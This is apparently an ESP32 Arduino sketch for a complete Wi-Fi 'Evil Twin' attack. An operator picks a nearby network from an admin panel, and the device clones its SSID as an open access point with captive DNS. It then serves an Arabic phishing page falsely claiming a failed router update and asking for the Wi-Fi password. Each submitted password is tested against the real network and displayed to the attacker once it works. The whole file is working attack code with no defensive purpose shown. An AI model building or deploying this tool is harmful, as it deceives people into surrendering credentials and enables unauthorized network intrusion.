#include <Arduino.h>
#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>

typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
} _Network;

const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer webServer(80); // تغيير النوع ليتناسب مع ESP32

_Network _networks[16];
_Network _selectedNetwork;

void clearArray() {
  for (int i = 0; i < 16; i++) {
    _networks[i] = _Network{"", 0, {0,0,0,0,0,0}};
  }
}

String _correct = "";
String _tryPassword = "";

#define SUBTITLE "مشكلة في الاتصال"
#define TITLE "<span style='text-shadow: 1px 1px black;color:yellow;font-size:7vw;'>&#9888;</span> فشل في تحديث الجهاز"
#define BODY ".تعذر تحديث نظام الراوتر تلقائياً <br><br> .للرجوع للإصدار السابق والتحديث يدوياً، يرجى إدخال كلمة المرور" 

String header(String t) {
  String a = String(_selectedNetwork.ssid);
  String CSS =
      "article { background: #f2f2f2; padding: 1.3em; }"
      "body { color: #333; font-family: sans-serif; font-size: 18px; line-height: 24px; margin: 0; padding: 0; direction: rtl; }"
      "div { padding: 0.5em; }"
      "h1 { margin: 0.5em 0 0 0; padding: 0.5em; font-size:7vw;}"
      "input { width: 100%; padding: 9px 10px; margin: 8px 0; box-sizing: border-box; border: 1px solid #555555; border-radius: 10px; }"
      "label { color: #333; display: block; font-style: italic; font-weight: bold; }"
      "nav { background: #0066ff; color: #fff; display: block; font-size: 1.3em; padding: 1em; }"
      "nav b { display: block; font-size: 1.5em; margin-bottom: 0.5em; }";
  String h =
      "<!DOCTYPE html><html>"
      "<head><title>" + a + " :: " + t + "</title>"
      "<meta name=viewport content=\"width=device-width,initial-scale=1\">"
      "<style>" + CSS + "</style>"
      "<meta charset=\"UTF-8\"></head>"
      "<body><nav><b>" + a + "</b> " + SUBTITLE + "</nav><div><h1>" + t + "</h1></div><div>";
  return h;
}

String footer() {
  return "</div><div class=q><a>&#169; All rights reserved.</a></div></body></html>";
}

String indexPage() {
  return header(TITLE) + "<div>" + BODY +
         "</div><div><form action='/' method=post><label>كلمة المرور الخاصة بشبكة الـ Wifi: </label>"
         "<input type=password id='password' name='password' minlength='8'>"
         "<input type=submit value='Continue'></form>" + footer();
}

String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += "0";
    str += String(b[i], HEX);
    if (i < size - 1) str += ":";
  }
  return str;
}

void performScan() {
  int n = WiFi.scanNetworks();
  clearArray();
  if (n >= 0) {
    for (int i = 0; i < n && i < 16; ++i) {
      _networks[i].ssid = WiFi.SSID(i);
      _networks[i].ch = WiFi.channel(i);
      memcpy(_networks[i].bssid, WiFi.BSSID(i), 6);
    }
  }
}

bool hotspot_active = false;

String _tempHTML =
  "<html><head><meta charset='UTF-8'><meta name='viewport' content='initial-scale=1.0, width=device-width'>"
  "<style>body{font-family:sans-serif;} .content {max-width: 500px;margin: auto;}table, th, td {border: 1px solid black;border-collapse: collapse;padding:10px; text-align:center; width:100%;}</style>"
  "</head><body><div class='content'><h2>Admin Panel</h2>"
  "<div>"
  "<form style='display:inline-block;' method='post' action='/?hotspot={hotspot}'>"
  "<button style='padding:10px 20px; '{disabled}>{hotspot_button}</button></form>"
  "</div><br>"
  "<table><tr><th>SSID</th><th>CH</th><th>Select</th></tr>";

void handleResult() {
  if (WiFi.status() != WL_CONNECTED) {
    webServer.send(200, "text/html", "<html><head><meta charset='UTF-8'><script>setTimeout(function(){window.location.href='/'}, 3000);</script></head><body><center><h2 style='color:red;'>كلمة المرور خاطئة</h2><p>يرجى المحاولة مرة أخرى.</p></center></body></html>");
    Serial.println("Wrong password tried!");
  } else {
    _correct = "تم الحصول على كلمة المرور بنجاح: " + _tryPassword;
    hotspot_active = false;
    dnsServer.stop();
    WiFi.softAPdisconnect(true);
    WiFi.softAP("Dr. Hacker", "0123456789");
    dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));
    Serial.println(_correct);
  }
}

void handleIndex() {
  if (webServer.hasArg("ap")) {
    for (int i = 0; i < 16; i++) {
      if (bytesToStr(_networks[i].bssid, 6) == webServer.arg("ap")) {
        _selectedNetwork = _networks[i];
      }
    }
  }

  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start") {
      hotspot_active = true;
      WiFi.softAPdisconnect(true);
      WiFi.softAP(_selectedNetwork.ssid.c_str());
    } else {
      hotspot_active = false;
      WiFi.softAPdisconnect(true);
      WiFi.softAP("Dr. Hacker", "0123456789");
    }
    webServer.sendHeader("Location", "/");
    webServer.send(302, "text/plain", "");
    return;
  }

  if (!hotspot_active) {
    String html = _tempHTML;
    for (int i = 0; i < 16; ++i) {
      if (_networks[i].ssid == "") break;
      html += "<tr><td>" + _networks[i].ssid + "</td><td>" + String(_networks[i].ch) + "</td><td>";
      html += "<form method='post' action='/?ap=" + bytesToStr(_networks[i].bssid, 6) + "'>";
      if (bytesToStr(_selectedNetwork.bssid, 6) == bytesToStr(_networks[i].bssid, 6)) {
        html += "<button style='background-color:#90ee90;'>Selected</button>";
      } else {
        html += "<button>Select</button>";
      }
      html += "</form></td></tr>";
    }
    html.replace("{hotspot_button}", hotspot_active ? "Stop" : "Start EvilTwin");
    html.replace("{hotspot}", hotspot_active ? "stop" : "start");
    html.replace("{disabled}", _selectedNetwork.ssid == "" ? "disabled" : "");
    html += "</table>";
    if (_correct != "") html += "<br><div style='color:green; font-weight:bold;'>" + _correct + "</div>";
    html += "</div></body></html>";
    webServer.send(200, "text/html", html);
  } else {
    if (webServer.hasArg("password")) {
      _tryPassword = webServer.arg("password");
      WiFi.begin(_selectedNetwork.ssid.c_str(), _tryPassword.c_str());
      webServer.send(200, "text/html", "<html><head><script>setTimeout(function(){window.location.href='/result';}, 10000);</script></head><body><center><h2>Verifying, please wait...</h2></center></body></html>");
    } else {
      webServer.send(200, "text/html", indexPage());
    }
  }
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
  WiFi.softAP("Dr. Hacker", "0123456789");
  dnsServer.start(DNS_PORT, "*", IPAddress(192, 168, 4, 1));

  webServer.on("/", handleIndex);
  webServer.on("/result", handleResult);
  webServer.onNotFound(handleIndex);
  webServer.begin();
  performScan();
}

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();
  static unsigned long lastScan = 0;
  if (millis() - lastScan > 15000 && !hotspot_active) {
    performScan();
    lastScan = millis();
  }
}
